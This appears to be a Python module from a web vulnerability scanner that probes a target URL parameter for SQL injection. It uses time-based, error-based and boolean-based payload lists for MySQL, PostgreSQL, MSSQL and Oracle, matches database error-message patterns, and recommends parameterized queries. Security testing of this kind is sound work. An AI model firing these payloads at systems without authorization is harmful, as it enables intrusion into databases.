"""
SQL Injection Active Tester

Tests for SQL injection vulnerabilities using:
1. Time-based blind SQL injection (timing delays)
2. Error-based SQL injection (database error messages)
3. Boolean-based SQL injection (response differences)
"""

import re
import time
import statistics
from . import ActiveTester, logger


class SQLiActiveTester(ActiveTester):
    """Active SQL injection tester with multiple detection methods"""

    def __init__(self):
        super().__init__(safe_mode=True, timeout=15)

        # Time-based payloads for different databases
        self.time_based_payloads = {
            'MySQL': [
                "' OR SLEEP(5)--",
                "' AND SLEEP(5)--",
                "1' AND SLEEP(5)--",
                "' OR IF(1=1, SLEEP(5), 0)--",
            ],
            'PostgreSQL': [
                "' OR pg_sleep(5)--",
                "'; SELECT pg_sleep(5)--",
                "' AND 1=(SELECT 1 FROM pg_sleep(5))--",
            ],
            'MSSQL': [
                "'; WAITFOR DELAY '00:00:05'--",
                "' OR WAITFOR DELAY '00:00:05'--",
                "1' WAITFOR DELAY '00:00:05'--",
            ],
            'Oracle': [
                "' OR DBMS_LOCK.SLEEP(5)--",
                "' AND DBMS_LOCK.SLEEP(5)--",
            ]
        }

        # Error-based payloads to trigger database errors
        self.error_payloads = [
            "'",  # Basic quote
            "''",  # Double quote
            "' OR '1'='1",
            "' AND '1'='2",
            "admin'--",
            "' OR 1=1--",
            "' OR 'x'='x",
            "') OR ('1'='1",
            "' UNION SELECT NULL--",
            "' AND 1=CONVERT(int, 'abc')--",  # Type conversion error
        ]

        # Boolean-based payloads for true/false testing
        self.boolean_payloads = {
            'true': [
                "' OR '1'='1",
                "' OR 1=1--",
                "admin' OR '1'='1'--",
            ],
            'false': [
                "' OR '1'='2",
                "' OR 1=2--",
                "admin' OR '1'='2'--",
            ]
        }

        # Database error patterns
        self.sql_error_patterns = [
            # MySQL
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"check the manual that corresponds to your MySQL",

            # PostgreSQL
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"PG::SyntaxError",

            # MSSQL
            r"Driver.*SQL[\-\_\ ]*Server",
            r"OLE DB.*SQL Server",
            r"(\W|\A)SQL Server.*Driver",
            r"Warning.*mssql_",
            r"Microsoft SQL Native Client error",

            # Oracle
            r"ORA-[0-9]+",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*oci_",

            # SQLite
            r"SQLite.*error",
            r"sqlite3.OperationalError",

            # Generic
            r"SQL error",
            r"syntax error.*SQL",
            r"unclosed quotation mark",
            r"unterminated string literal",
        ]

    def test_all_methods(self, url, parameter='id', method='GET'):
        """
        Test URL using all SQL injection detection methods.

        Args:
            url: Target URL
            parameter: Parameter to inject
            method: HTTP method

        Returns:
            dict: Combined results from all methods
        """
        logger.info(f"Testing SQL injection on {url} (parameter: {parameter})")

        results = {
            'vulnerable': False,
            'methods_tested': [],
            'confidence': 0.0,
            'findings': []
        }

        # Method 1: Time-based blind SQLi
        time_result = self.test_timing_based(url, parameter, method)
        results['methods_tested'].append('time-based')

        if time_result['vulnerable']:
            results['vulnerable'] = True
            results['findings'].append(time_result)
            results['confidence'] = max(results['confidence'], time_result['confidence'])
            logger.info("✓ Time-based SQL injection confirmed")
            return results  # High confidence, no need for other tests

        # Method 2: Error-based SQLi
        error_result = self.test_error_based(url, parameter, method)
        results['methods_tested'].append('error-based')

        if error_result['vulnerable']:
            results['vulnerable'] = True
            results['findings'].append(error_result)
            results['confidence'] = max(results['confidence'], error_result['confidence'])
            logger.info("✓ Error-based SQL injection confirmed")
            return results  # Also high confidence

        # Method 3: Boolean-based SQLi
        boolean_result = self.test_boolean_based(url, parameter, method)
        results['methods_tested'].append('boolean-based')

        if boolean_result['vulnerable']:
            results['vulnerable'] = True
            results['findings'].append(boolean_result)
            results['confidence'] = max(results['confidence'], boolean_result['confidence'])
            logger.info("✓ Boolean-based SQL injection confirmed")

        if not results['vulnerable']:
            logger.info("No SQL injection detected")

        return results

    def test_timing_based(self, url, parameter='id', method='GET'):
        """
        Test for blind SQL injection using timing delays.

        Args:
            url: Target URL
            parameter: Parameter to inject
            method: HTTP method

        Returns:
            dict: Test results with timing evidence
        """
        logger.info("Testing time-based blind SQL injection...")

        # Get baseline timing
        baseline = self.calculate_baseline(url, 'normal', method, parameter, samples=5)

        if not baseline:
            return {
                'vulnerable': False,
                'error': 'Could not establish baseline'
            }

        baseline_avg = baseline['avg_time']
        baseline_max = baseline['max_time']

        logger.info(f"Baseline timing: {baseline_avg:.2f}s (max: {baseline_max:.2f}s)")

        vulnerable_payloads = []

        # Test each database type
        for db_type, payloads in self.time_based_payloads.items():
            for payload in payloads:
                self.log_test('SQLi-Time', url, payload, 'testing...')

                response = self.send_payload(url, payload, method, parameter)

                if 'error' in response:
                    continue

                response_time = response['time']

                # If response took significantly longer (at least 4 seconds more)
                # Allow 1 second margin for network variance
                if response_time > (baseline_avg + 4.0):
                    delay = response_time - baseline_avg

                    vulnerable_payloads.append({
                        'payload': payload,
                        'database': db_type,
                        'baseline_time': baseline_avg,
                        'injection_time': response_time,
                        'delay': delay,
                        'expected_delay': 5.0
                    })

                    logger.info(f"✓ Timing delay detected: {delay:.2f}s")

                    # One confirmed is enough
                    break

            if vulnerable_payloads:
                break  # Found vulnerable DB type

        if vulnerable_payloads:
            return {
                'vulnerable': True,
                'method': 'time-based-blind',
                'confidence': self.calculate_timing_confidence(vulnerable_payloads),
                'database_type': vulnerable_payloads[0]['database'],
                'proof': vulnerable_payloads,
                'recommendation': self.get_sqli_fix_recommendation()
            }

        return {
            'vulnerable': False,
            'method': 'time-based-blind',
            'confidence': 0.0
        }

    def test_error_based(self, url, parameter='id', method='GET'):
        """
        Test for SQL injection through error messages.

        Args:
            url: Target URL
            parameter: Parameter to inject
            method: HTTP method

        Returns:
            dict: Test results with error evidence
        """
        logger.info("Testing error-based SQL injection...")

        vulnerable_payloads = []

        for payload in self.error_payloads:
            self.log_test('SQLi-Error', url, payload, 'testing...')

            response = self.send_payload(url, payload, method, parameter)

            if 'error' in response:
                continue

            content = response['content']

            # Check for SQL error messages
            for pattern in self.sql_error_patterns:
                match = re.search(pattern, content, re.IGNORECASE)

                if match:
                    error_text = match.group(0)
                    evidence = self.extract_evidence(content, error_text, 200)

                    # Determine database type from error
                    db_type = self.identify_database(error_text)

                    vulnerable_payloads.append({
                        'payload': payload,
                        'error_pattern': pattern,
                        'error_text': error_text,
                        'evidence': evidence,
                        'database': db_type
                    })

                    logger.info(f"✓ SQL error detected: {db_type}")
                    break

        if vulnerable_payloads:
            return {
                'vulnerable': True,
                'method': 'error-based',
                'confidence': 0.90,  # High confidence for error-based
                'database_type': vulnerable_payloads[0]['database'],
                'proof': vulnerable_payloads,
                'recommendation': self.get_sqli_fix_recommendation()
            }

        return {
            'vulnerable': False,
            'method': 'error-based',
            'confidence': 0.0
        }

    def test_boolean_based(self, url, parameter='id', method='GET'):
        """
        Test for boolean-based blind SQL injection.

        Args:
            url: Target URL
            parameter: Parameter to inject
            method: HTTP method

        Returns:
            dict: Test results with boolean logic evidence
        """
        logger.info("Testing boolean-based blind SQL injection...")

        # Get baseline response
        baseline_response = self.send_payload(url, '1', method, parameter)

        if 'error' in baseline_response:
            return {
                'vulnerable': False,
                'error': 'Could not get baseline response'
            }

        baseline_content = baseline_response['content']
        baseline_length = len(baseline_content)

        differences = []

        # Test true conditions (should match baseline)
        for true_payload in self.boolean_payloads['true']:
            true_response = self.send_payload(url, true_payload, method, parameter)

            if 'error' in true_response:
                continue

            true_length = len(true_response['content'])
            true_similarity = self.calculate_similarity(baseline_content, true_response['content'])

            # Test false conditions (should differ from baseline)
            for false_payload in self.boolean_payloads['false']:
                false_response = self.send_payload(url, false_payload, method, parameter)

                if 'error' in false_response:
                    continue

                false_length = len(false_response['content'])
                false_similarity = self.calculate_similarity(baseline_content, false_response['content'])

                # If true is similar to baseline and false is different, likely vulnerable
                if true_similarity > 0.9 and false_similarity < 0.7:
                    differences.append({
                        'true_payload': true_payload,
                        'false_payload': false_payload,
                        'true_similarity': true_similarity,
                        'false_similarity': false_similarity,
                        'baseline_length': baseline_length,
                        'true_length': true_length,
                        'false_length': false_length
                    })

                    logger.info(f"✓ Boolean condition difference detected")

        if differences:
            return {
                'vulnerable': True,
                'method': 'boolean-based-blind',
                'confidence': 0.75,  # Medium-high confidence
                'proof': differences,
                'recommendation': self.get_sqli_fix_recommendation()
            }

        return {
            'vulnerable': False,
            'method': 'boolean-based-blind',
            'confidence': 0.0
        }

    def calculate_timing_confidence(self, vulnerable_payloads):
        """Calculate confidence for timing-based detection"""
        if not vulnerable_payloads:
            return 0.0

        payload = vulnerable_payloads[0]
        delay = payload['delay']
        expected = payload.get('expected_delay', 5.0)

        # Perfect timing match = high confidence
        if abs(delay - expected) < 1.0:
            return 0.95

        # Close enough (4-6 seconds for 5 second delay)
        if abs(delay - expected) < 2.0:
            return 0.85

        # Longer delays are also good evidence
        if delay >= expected:
            return 0.80

        return 0.70

    def calculate_similarity(self, str1, str2):
        """Calculate similarity between two strings (simple method)"""
        if not str1 or not str2:
            return 0.0

        # Use length ratio as simple similarity metric
        len_ratio = min(len(str1), len(str2)) / max(len(str1), len(str2))

        # Count common substrings
        shorter = str1 if len(str1) < len(str2) else str2
        longer = str2 if len(str1) < len(str2) else str1

        common_chars = sum(1 for c in shorter if c in longer)
        char_ratio = common_chars / len(shorter) if shorter else 0

        return (len_ratio + char_ratio) / 2

    def identify_database(self, error_text):
        """Identify database type from error message"""
        error_lower = error_text.lower()

        if 'mysql' in error_lower:
            return 'MySQL'
        elif 'postgresql' in error_lower or 'postgres' in error_lower:
            return 'PostgreSQL'
        elif 'sql server' in error_lower or 'mssql' in error_lower:
            return 'Microsoft SQL Server'
        elif 'oracle' in error_lower or 'ora-' in error_lower:
            return 'Oracle'
        elif 'sqlite' in error_lower:
            return 'SQLite'
        else:
            return 'Unknown'

    def get_sqli_fix_recommendation(self):
        """Generate fix recommendations for SQL injection"""
        return {
            'fix': 'Use parameterized queries (prepared statements) instead of string concatenation',
            'code_example': '''
# Python example with parameterized query

# BAD - String concatenation
user_id = request.args.get('id')
query = f"SELECT * FROM users WHERE id = {user_id}"
cursor.execute(query)

# GOOD - Parameterized query
user_id = request.args.get('id')
query = "SELECT * FROM users WHERE id = ?"
cursor.execute(query, (user_id,))

# Also consider using an ORM like SQLAlchemy
from sqlalchemy import select
stmt = select(User).where(User.id == user_id)
result = session.execute(stmt)
''',
            'references': [
                'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html',
                'https://owasp.org/www-community/attacks/SQL_Injection'
            ]
        }
